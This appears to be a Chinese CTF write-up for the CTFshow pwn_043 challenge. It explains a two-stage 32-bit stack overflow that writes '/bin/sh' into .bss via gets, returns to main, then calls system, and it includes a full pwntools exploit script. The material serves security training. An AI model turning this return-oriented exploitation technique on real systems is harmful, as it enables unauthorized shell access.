---
title: "CTFshow PWN 入门 pwn_043（32位栈溢出：gets 写入 .bss + 二次溢出）"
date: "2026-12-08"
category: "Pwn"
platform: "CTFshow"
tags: ["Pwn", "栈溢出", "ROP", "32位", "bss段", "二次溢出"]
summary: "程序既没有 \"/bin/sh\" 也没有 \"sh\" 替代字符串；通过第 1 次溢出调用 gets(buf2) 将 \"/bin/sh\" 写入固定的 .bss 段符号并跳回 main，再通过第 2 次溢出调用 system(buf2) 获取 shell。"
attachments:
  - file: "files/pwn"
    title: "题目附件 pwn"
    note: "ELF 可执行文件"
  - file: "files/exp.py"
    title: "EXP 脚本"
    note: "pwntools 解题脚本"
---

## 题目信息

- **题目名称**：`pwn_043`
- **题目来源**：CTFshow — PWN — 入门（`03_栈溢出`）
- **题目提示**：`This time there is no replacement! How to do?`
- **目标**：程序里既没有 `"/bin/sh"`，也没有 `"sh"` 等替代字符串，需要自己把 `"/bin/sh"` 写入程序的可写内存区域（如 `.bss` 段全局变量 `buf2`），再调用 `system(buf2)` 获取 shell。

使用 `checksec pwn` 查看程序架构与保护机制：

![checksec 检查结果](/assets/posts/ctfshow-pwn-043/checksec.jpg)

- `Arch: i386-32-little`：32 位小端序 ELF 可执行文件（cdecl 栈传参）。
- `Stack: No canary found`：未开启 Canary 栈保护。
- `NX: NX enabled`：栈不可执行。
- `PIE: No PIE (0x8048000)`：未开启地址随机化，PLT 函数地址、`.bss` 全局变量地址和 `main` 地址全部固定。
- `Stripped: No`：保留符号表，可直接用 `pwntools` 的 `ELF('./pwn')` 读取 `gets`、`system`、`main` 和 `buf2` 的地址。

## 解题步骤

### 1. 思路拆解：为什么需要“两次溢出 + `.bss` 段（`buf2`）”？

1. **为什么不能直接写入栈上？**
   在开启系统 ASLR 时，每次运行栈地址都是随机的，在没有泄露栈地址前无法预测字符串在栈上的准确位置；而 `No PIE` 条件下，**程序自身的 `.bss` / `.data` 段地址是固定不变且具备读写权限（`RW-`）的**，非常适合用来存放自己输入的 `"/bin/sh"`。
2. **为什么要跳回 `main` 做二次溢出？**
   第一次溢出时，我们要先调用 `gets(buf2)` 把 `"/bin/sh"` 读进 `buf2`；但 `gets` 返回后如果没有回到输入点，程序就会直接崩溃或结束，无法再触发第二次跳转去执行 `system(buf2)`。因此把 `gets` 的返回地址设为 `main`（`main_addr`），让程序重新输出横幅并等待第二次输入。

### 2. 两次 Payload 的 32 位栈帧布局

已知溢出偏移 `offset = 112`，通过 `ELF('./pwn')` 获取符号地址：
- `gets_plt = elf.plt['gets']`
- `system_plt = elf.plt['system']`
- `main_addr = elf.symbols['main']`
- `buf2_addr = elf.symbols['buf2']`

**第一次溢出（`payload1`）：写入 `"/bin/sh"` 并返回 `main`**

```text
[ 112 字节填充 ('a' * 112) ]  -> 覆盖局部变量与 Saved EBP
[ p32(gets_plt)            ]  -> 覆盖返回地址，跳转到 gets@plt
[ p32(main_addr)           ]  -> gets() 的返回地址：读完后跳回 main 重新开始
[ p32(buf2_addr)           ]  -> gets() 的第 1 个参数：把输入写入 .bss 段的 buf2
```

紧接着发送 `p.sendline(b'/bin/sh')`，`gets(buf2)` 就会把 `"/bin/sh\x00"` 写入 `buf2_addr`，随后返回到 `main` 重新进入输入流程。

**第二次溢出（`payload2`）：调用 `system(buf2)`**

```text
[ 112 字节填充 ('a' * 112) ]  -> 再次覆盖局部变量与 Saved EBP
[ p32(system_plt)          ]  -> 覆盖返回地址，跳转到 system@plt
[ p32(0)                   ]  -> system() 的返回地址（占位）
[ p32(buf2_addr)           ]  -> system() 的第 1 个参数：指向已写入 "/bin/sh" 的 buf2
```

### 3. EXP 与运行结果

```python
from pwn import *

p = process('./pwn')
elf = ELF('./pwn')
offset = 112
gets_plt = elf.plt['gets']
system_plt = elf.plt['system']
main_addr = elf.symbols['main']
buf2_addr = elf.symbols['buf2']

payload1 = b'a' * offset + p32(gets_plt) + p32(main_addr) + p32(buf2_addr)
p.sendline(payload1)
p.sendline(b'/bin/sh')

payload2 = b'a' * offset + p32(system_plt) + p32(0) + p32(buf2_addr)
p.sendline(payload2)
p.interactive()
```

本地运行 `python3 exp.py` 可以看到 `CTFshow` 横幅被打印了**两次**（印证 `gets` 执行完后成功跳回了 `main`），随后成功执行 `ls` 拿到 shell：

![本地运行 exp.py 两次进入 main 并成功拿到 shell](/assets/posts/ctfshow-pwn-043/exp-run.jpg)

## 复盘

- **“没现成字符串”的标准解法**：当程序没有 `"/bin/sh"` 或替代命令串，但存在输入函数（`gets` / `read` / `scanf`）和固定可写区域（`.bss` / `.data`）时，利用「写字符串到固定地址 + 返回输入点 + 调用 `system(目标地址)`」的二次溢出即可解决。
- 如果 `gets` 参数位置只需要传入 1 个参数，32 位下甚至也可以用 `pop_ret`（清理栈上参数）把 `gets` 和 `system` 串在同一次 Payload 里；不过直接跳回 `main` 重入是最直观、最稳妥的写法。
